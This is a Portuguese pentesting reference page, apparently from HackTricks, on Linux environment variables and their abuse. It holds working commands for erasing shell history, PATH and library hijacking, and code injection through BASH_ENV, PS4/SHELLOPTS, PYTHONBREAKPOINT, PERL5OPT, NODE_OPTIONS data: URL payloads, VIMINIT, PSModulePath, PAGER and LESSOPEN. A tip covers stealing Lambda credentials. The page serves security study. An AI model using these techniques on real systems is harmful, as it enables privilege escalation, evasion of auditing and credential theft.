# <span class="translation-source-anchor" id="linux-environment-variables"></span>Variáveis de ambiente do Linux

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Variáveis globais

As variáveis globais **serão** herdadas pelos **processos filhos**.

Você pode criar uma variável global para sua sessão atual fazendo:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Essa variável estará acessível nas sessões atuais e nos processos filhos delas.

Você pode **remover** uma variável fazendo:

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Variáveis locais

As **variáveis locais** só podem ser **acessadas** pelo **shell/script atual**.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Listar as variáveis atuais

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

O conteúdo de `/proc/*/environ` é separado por **NUL**, então estas alternativas geralmente são mais fáceis de ler:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Se estiver procurando **credenciais** ou **configurações interessantes de serviços** em ambientes herdados, consulte também [Linux Post Exploitation](../post-exploitation/README.md).

## <span class="translation-source-anchor" id="common-variables"></span>Variáveis comuns

De: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – a tela usada pelo **X**. Essa variável geralmente é definida como **:0.0**, o que significa a primeira tela no computador atual.
- **EDITOR** – o editor de texto preferido do usuário.
- **HISTFILESIZE** – o número máximo de linhas contidas no arquivo de histórico.
- **HISTSIZE** – o número de linhas adicionadas ao arquivo de histórico quando o usuário termina a sessão.
- **HOME** – seu diretório pessoal.
- **HOSTNAME** – o nome do host do computador.
- **LANG** – seu idioma atual.
- **MAIL** – o local da caixa de correio do usuário. Geralmente **/var/spool/mail/USER**.
- **MANPATH** – a lista de diretórios nos quais procurar páginas de manual.
- **OSTYPE** – o tipo de sistema operacional.
- **PS1** – o prompt padrão do bash.
- **PATH** – armazena o caminho de todos os diretórios que contêm arquivos binários que você quer executar especificando apenas o nome do arquivo, sem usar um caminho relativo ou absoluto.
- **PWD** – o diretório de trabalho atual.
- **SHELL** – o caminho para o shell de comandos atual (por exemplo, **/bin/bash**).
- **TERM** – o tipo de terminal atual (por exemplo, **xterm**).
- **TZ** – seu fuso horário.
- **USER** – seu nome de usuário atual.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Variáveis interessantes para exploração

Nem todas as variáveis são igualmente úteis. Do ponto de vista ofensivo, priorize as variáveis que alteram **caminhos de pesquisa**, **arquivos de inicialização**, **o comportamento do vinculador dinâmico** ou **auditoria/registro**.

### **HISTFILESIZE**

Altere o **valor desta variável para 0** para que, ao **encerrar sua sessão** , o **arquivo de histórico** (\~/.bash_history) seja **truncado para 0 linhas**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Altere o **valor desta variável para 0** para que os comandos **não sejam mantidos no histórico em memória** e não sejam gravados de volta no **arquivo de histórico** (\~/.bash_history).

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Se o **valor desta variável estiver definido como `ignorespace` ou `ignoreboth`**, qualquer comando precedido por um espaço extra não será salvo no histórico.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Aponte o **arquivo de histórico** para **`/dev/null`** ou desconfigure-o completamente. Isso costuma ser mais confiável do que apenas alterar o tamanho do histórico.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy e https_proxy

Os processos usarão o **proxy** declarado aqui para se conectar à internet por meio de **http ou https**.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy e no_proxy

- `all_proxy`: proxy padrão para ferramentas/protocolos que o reconhecem.
- `no_proxy`: lista de exceções (hosts/domínios/CIDRs) que devem se conectar diretamente.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

Dependendo da ferramenta, podem ser usadas variantes em minúsculas e maiúsculas (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE e SSL_CERT_DIR

Os processos confiarão nos certificados indicados **nessas variáveis de ambiente**. Isso é útil para fazer com que ferramentas como **`curl`**, **`git`**, clientes HTTP do Python ou gerenciadores de pacotes confiem em uma CA controlada pelo invasor (por exemplo, para fazer uma proxy de interceptação parecer legítima).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Se um wrapper/script privilegiado executa comandos **sem caminhos absolutos**, vence o **primeiro diretório controlado pelo invasor** em `PATH`. Esse é o mecanismo por trás de muitos **sequestros de PATH** no `sudo`, em tarefas do cron, wrappers de shell e auxiliares SUID personalizados. Procure por `env_keep+=PATH`, `secure_path` fraco ou wrappers que chamem `tar`, `service`, `cp`, `python` etc. pelo nome.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

Para ver cadeias completas de escalonamento de privilégios que abusam de `PATH`, consulte [Escalonamento de privilégios no Linux](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME e XDG_CONFIG_HOME**

`HOME` não é apenas uma referência a um diretório: muitas ferramentas carregam automaticamente **arquivos ocultos de configuração**, **plugins** e **configurações por usuário** de `$HOME` ou `$XDG_CONFIG_HOME`. Se um fluxo de trabalho privilegiado preserva esses valores, a **injeção de configuração** pode ser mais fácil do que sequestrar um binário.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Entre os alvos interessantes estão `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` e arquivos específicos de ferramentas, como `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH e LD_AUDIT**

Essas variáveis influenciam o **linker dinâmico**:

- `LD_PRELOAD`: força o carregamento antecipado de objetos compartilhados adicionais.
- `LD_LIBRARY_PATH`: adiciona diretórios ao início da lista de busca por bibliotecas.
- `LD_AUDIT`: carrega bibliotecas de auditoria que observam o carregamento de bibliotecas e a resolução de símbolos.

Essas variáveis são extremamente valiosas para **interceptação**, **instrumentação** e **escalonamento de privilégios** se um comando privilegiado as preservar. No modo de **execução segura** (`AT_SECURE`, por exemplo, setuid/setgid/capabilities), o carregador remove ou restringe muitas dessas variáveis. No entanto, bugs no parser nessa etapa inicial do carregador ainda têm grande impacto, pois são executados **antes** do programa de destino.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` altera o comportamento inicial da glibc (por exemplo, os parâmetros ajustáveis do alocador) e é muito útil em laboratórios de exploração. Também é importante do ponto de vista da segurança, pois o **carregador dinâmico a analisa muito cedo**. O bug **Looney Tunables** de 2023 foi um bom lembrete de que uma única variável de ambiente analisada pelo carregador pode se tornar um **mecanismo local de escalonamento de privilégios** contra programas SUID.<sup>[[6]](#references)</sup>

Para a CVE-2023-4911, compare a **versão do pacote da distribuição instalada** com a versão corrigida do fornecedor e verifique qual carregador é realmente usado nos novos processos. Uma string de versão upstream, por si só, não é confiável: o Debian retroportou o parser vulnerável para seu pacote 2.31, enquanto outras distribuições retroportaram correções sem alterar o número da versão upstream. Uma transição prática de privilégios também exige um alvo executável privilegiado cuja mudança de identidade não seja bloqueada por `NoNewPrivs`, uma montagem `nosuid` ou outra mitigação. Evite executar uma sonda de falha malformada de `GLIBC_TUNABLES` durante a enumeração passiva. Consulte o [rastreador do Ubuntu](https://ubuntu.com/security/CVE-2023-4911), o [rastreador do Debian](https://security-tracker.debian.org/tracker/CVE-2023-4911) e o [aviso de segurança da Red Hat](https://access.redhat.com/security/cve/cve-2023-4911) para verificar a aplicabilidade a cada versão; o [aviso de segurança](https://ubuntu.com/security/notices/USN-6409-1) do Ubuntu também recomenda reiniciar após a atualização.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV e ENV**

Se o **Bash** for iniciado de forma **não interativa**, ele verifica `BASH_ENV` e carrega esse arquivo antes de executar o script de destino. Quando o Bash é invocado como `sh` ou no modo interativo no estilo POSIX, `ENV` também pode ser consultada. Essa é uma maneira clássica de transformar um wrapper de shell em execução de código quando o ambiente é controlado por um invasor.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

O Bash ignora esses arquivos de inicialização quando os **IDs real e efetivo são diferentes**; `-p` preserva o ID efetivo, mas não habilita esses arquivos de inicialização, portanto o comportamento exato depende de como o wrapper invoca o shell. Tenha cuidado com wrappers privilegiados que chamam `setuid()`/`setgid()` **antes** de iniciar o Bash: quando os IDs voltarem a coincidir, o Bash poderá confiar em `BASH_ENV`, `ENV` e no estado relacionado do shell, que, de outra forma, seriam ignorados.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 + SHELLOPTS (rastreamento x)**

Quando o Bash é executado com **xtrace** habilitado, ele expande `PS4` e o exibe antes de cada comando rastreado. `PS4` é expandido como um prompt, portanto uma **substituição de comando** contida nele é executada. É importante notar que o próprio xtrace pode ser ativado apenas pelo ambiente, exportando `SHELLOPTS=xtrace` — não é necessário usar `-x` na linha de comando —, de modo que qualquer script Bash executado pela vítima se torna uma oportunidade de execução de código.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` não faz nada até que o xtrace esteja ativo (`SHELLOPTS=xtrace`, `set -x` ou `bash -x`), e o Bash descarta `SHELLOPTS` em contextos privilegiados/setuid, assim como `BASH_ENV`.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT e PYTHONBREAKPOINT**

Estas variáveis alteram a inicialização do Python:

- `PYTHONPATH`: precede os caminhos de busca de importação.
- `PYTHONHOME`: realoca a árvore da biblioteca padrão.
- `PYTHONSTARTUP`: executa um arquivo antes do prompt interativo.
- `PYTHONINSPECT=1`: entra no modo interativo após a conclusão de um script.
- `PYTHONBREAKPOINT`: invoca `package.module.callable` (e importa seu módulo) quando o código chega a `breakpoint()`.<sup>[[8]](#references)</sup>

São úteis contra scripts de manutenção, depuradores, shells e wrappers que chamam o Python com um ambiente controlável. `python -E` e `python -I` ignoram todas as variáveis `PYTHON*`.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Um exemplo recente do mundo real foi a escalada de privilégios local (LPE) do **needrestart** em 2024, em sistemas Ubuntu/Debian: o scanner de propriedade do root copiou `PYTHONPATH` de um processo sem privilégios a partir de `/proc/<PID>/environ` e, em seguida, executou o Python. O exploit publicado instalou `importlib/__init__.so` no caminho controlado pelo invasor, fazendo com que o Python executasse código do invasor durante sua própria inicialização, antes mesmo que o script codificado diretamente no auxiliar tivesse importância.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT e PERL5LIB**

O Perl tem variáveis de inicialização igualmente úteis:

- `PERL5LIB`: antepõe diretórios de bibliotecas.
- `PERL5OPT`: injeta opções como se estivessem em todas as linhas de comando do `perl`.

Isso pode forçar o **carregamento automático de módulos** ou alterar o comportamento do interpretador antes que o script-alvo faça algo interessante. O Perl ignora essas variáveis em contextos de **taint / setuid / setgid** , mas elas ainda são muito relevantes para wrappers executados normalmente como root, tarefas de CI, instaladores e regras personalizadas do sudoers.

Se uma regra do sudo permite substituições de ambiente e o comando privilegiado acaba iniciando o Perl, revise também `PERL5DB`. A documentação do Perl informa que `PERL5OPT=-d` inicia o depurador e que `PERL5DB` fornece o código de inicialização do depurador quando o Perl é iniciado com a opção `-d` isolada. Desdefinir apenas `PERL5LIB` e `PERLLIB` não elimina esse caminho. As variáveis precisam persistir através do sudo e do wrapper, e o processo Perl não pode ignorá-las por causa do taint ou do tratamento de set-ID; inspecione a regra exata e a cadeia de execução sem executar o auxiliar privilegiado durante o reconhecimento. Consulte a [referência das variáveis de ambiente do perlrun](https://perldoc.perl.org/perlrun#ENVIRONMENT).

O [caminho de busca `@INC` integrado ao Perl](https://perldoc.perl.org/perlvar#@INC) é outro limite de confiança dos módulos, mesmo sem variáveis de ambiente preservadas. Para um processo Perl privilegiado, correlacione uma instrução `use` ou `require` efetiva com o nome do módulo resolvido, a ordem de busca e a possibilidade de um usuário com menos privilégios criar ou substituir esse módulo em um diretório pesquisado. Um diretório de bibliotecas gravável, por si só, não prova que o processo privilegiado carregará código dele.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` acrescenta **opções da CLI do Node.js** antes das opções de cada processo `node` que herda o ambiente. Isso torna a variável útil contra wrappers, tarefas de CI, auxiliares do Electron e regras do sudo que acabam invocando o Node. Do ponto de vista ofensivo, as opções mais interessantes costumam ser:

- `--require <file>`: pré-carrega um arquivo CommonJS antes do script-alvo.
- `--import <module>`: pré-carrega um módulo ES antes do script-alvo.

O Node rejeita algumas opções perigosas em `NODE_OPTIONS`, mas `--require` e `--import` são explicitamente permitidas e processadas **antes** dos argumentos normais da linha de comando.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Pré-carregamento sem arquivos usando uma URL `data:`

Quando é possível definir `NODE_OPTIONS`, mas **não é possível gravar um arquivo** no alvo (sistema de arquivos somente leitura, API restrita, ambiente serverless etc.), `--import` aceita uma URL `data:text/javascript,`, de modo que a carga útil inteira fica dentro da própria variável de ambiente. O JavaScript precisa estar **totalmente codificado para URL** — o Node interpreta o valor como uma URL, portanto qualquer espaço literal (ou outro caractere não codificado) trunca a carga útil e gera um `SyntaxError`. Isso funciona no Node 20.6 ou posterior, onde `--import` está na lista de permissões de `NODE_OPTIONS`.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Essa é uma forma comum de transformar o controle de `NODE_OPTIONS` em RCE em **ambientes de nuvem gerenciados** cujas funções executam Node. Por exemplo, um invasor que só consegue alterar a configuração de uma função Lambda (`lambda:UpdateFunctionConfiguration`, sem `iam:PassRole`, sem atualizar o código) pode injetar `NODE_OPTIONS=--import data:text/javascript,<payload>` para executar código dentro da função e roubar as credenciais da função de execução. O módulo injetado é executado **antes** do manipulador, que ainda é executado normalmente depois.

Para cadeias de gadgets remotos que definem `NODE_OPTIONS` indiretamente (por exemplo, poluição de protótipo até RCE), consulte [esta outra página](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB e RUBYOPT**

Ruby oferece a mesma classe de abuso na inicialização:

- `RUBYLIB`: adiciona diretórios ao início do caminho de carregamento do Ruby.
- `RUBYOPT`: injeta opções de linha de comando, como `-r`, em cada invocação de `ruby`.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

As vulnerabilidades do **needrestart** de 2024 mostraram que isso não é apenas um truque de laboratório: o mesmo auxiliar executado como root, vulnerável ao abuso de `PYTHONPATH`, também podia ser induzido a executar Ruby com um `RUBYLIB` controlado por um invasor, carregando `enc/encdb.so` de um diretório do invasor.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT e EXINIT**

Vim/Neovim executam, durante uma inicialização normal, os comandos Ex contidos em `VIMINIT` (ou na alternativa `EXINIT`). Os comandos Ex incluem `:!cmd` e `:call system(...)`; portanto, controlar a variável resulta em execução de código sempre que uma vítima abre o Vim (um `sudo vim` como root, `crontab -e`, `visudo`, `git`/`less` iniciando o `$EDITOR` etc.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

O modo em lote (`vim -es`/`-Es`) ignora essas variáveis, mas uma inicialização interativa normal as executa.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS e profiler CLR**

O PowerShell Core (`pwsh`) é executado em Linux/macOS (e Windows) e é um **aplicativo .NET**; assim, várias variáveis de ambiente fazem com que qualquer invocação de `pwsh` com um ambiente herdado execute código — algo útil contra tarefas cron/systemd, executores de CI e wrappers privilegiados que iniciam o `pwsh` por meio de um shell.

- `PSModulePath`: o PowerShell pesquisa recursivamente todos os diretórios dessa lista em busca de módulos `.psd1`/`.psm1` e **carrega automaticamente** um deles na primeira vez que um comando exportado por ele é referenciado. Adicione um diretório ao início da lista e o código de nível superior do seu módulo será executado no momento da importação; como a resolução segue a ordem *Alias → Função → Cmdlet*, uma função exportada pode até se sobrepor a um cmdlet integrado chamado pela vítima.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: redireciona `powershell/Microsoft.PowerShell_profile.ps1`, executado na inicialização (a menos que se use `-NoProfile`).
- `DOTNET_STARTUP_HOOKS`: assembly gerenciado cujo `StartupHook.Initialize()` é executado antes de `Main` (compartilhado por todos os aplicativos .NET).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: a API de criação de perfil do CLR carrega uma biblioteca do invasor no processo durante a inicialização (as variáveis de caminho têm prioridade sobre o registro; `DOTNET_*` é o alias mais recente). No Windows PowerShell 5.1 (.NET Framework), use `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

No Windows, `PSExecutionPolicyPreference=Bypass` também remove a proteção que bloqueia scripts não assinados, fazendo com que um perfil/módulo instalado para esse fim seja realmente executado. Consulte a página dedicada para ver PoCs completos:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR e LESSOPEN**

Algumas ferramentas não apenas leem um caminho do ambiente; elas passam o valor para um **shell**, um **editor** ou um **pré-processador de entrada**. Isso torna as seguintes variáveis especialmente interessantes quando um wrapper privilegiado executa `git`, `man`, `less` ou visualizadores de texto semelhantes:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: escolha o comando do paginador.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: escolha o comando do editor, muitas vezes com argumentos.
- `LESSOPEN`, `LESSCLOSE`: defina pré e pós-processadores que são executados quando `less` abre um arquivo.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

O Git também permite **injetar configuração apenas no ambiente** , sem tocar no disco, por meio de `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, e `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Do ponto de vista pós-exploração, lembre-se também de que ambientes herdados geralmente contêm **credenciais**, **configurações de proxy**, **tokens de serviço** ou **chaves de nuvem**. Consulte [Exploração pós-comprometimento no Linux](../post-exploitation/README.md) para `/proc/<PID>/environ` e a busca por `systemd` `Environment=`.

### PS1

Altere a aparência do seu prompt.

[**Isto é um exemplo**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT e PERL5LIB - PS1: Isto é um exemplo](<../images/image (897).png>)

Usuário comum:

![PERL5OPT e PERL5LIB - PS1: Um, dois e três trabalhos em segundo plano](<../images/image (740).png>)

Um, dois e três trabalhos em segundo plano:

![PERL5OPT e PERL5LIB - PS1: Um, dois e três trabalhos em segundo plano](<../images/image (145).png>)

Um trabalho em segundo plano, um suspenso e o último comando não terminou corretamente:

![PERL5OPT e PERL5LIB - PS1: Um trabalho em segundo plano, um suspenso e o último comando não terminou corretamente](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Manual do GNU Bash - Arquivos de inicialização do Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - página de manual do Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - Escalonamentos locais de privilégios no needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Documentação da CLI do Node.js - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Variáveis de ambiente comuns - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - Escalonamento local de privilégios no ld.so da glibc - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [Manual do GNU Bash - Variáveis do Bash (`PS4`) e o comando interno Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - breakpoint() integrado e PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Documentação do Vim - starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [sobre PSModulePath e o carregamento automático de módulos do PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [configurações de depuração e criação de perfil do .NET (variáveis de criação de perfil `CORECLR_`/`DOTNET_`/`COR_`)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
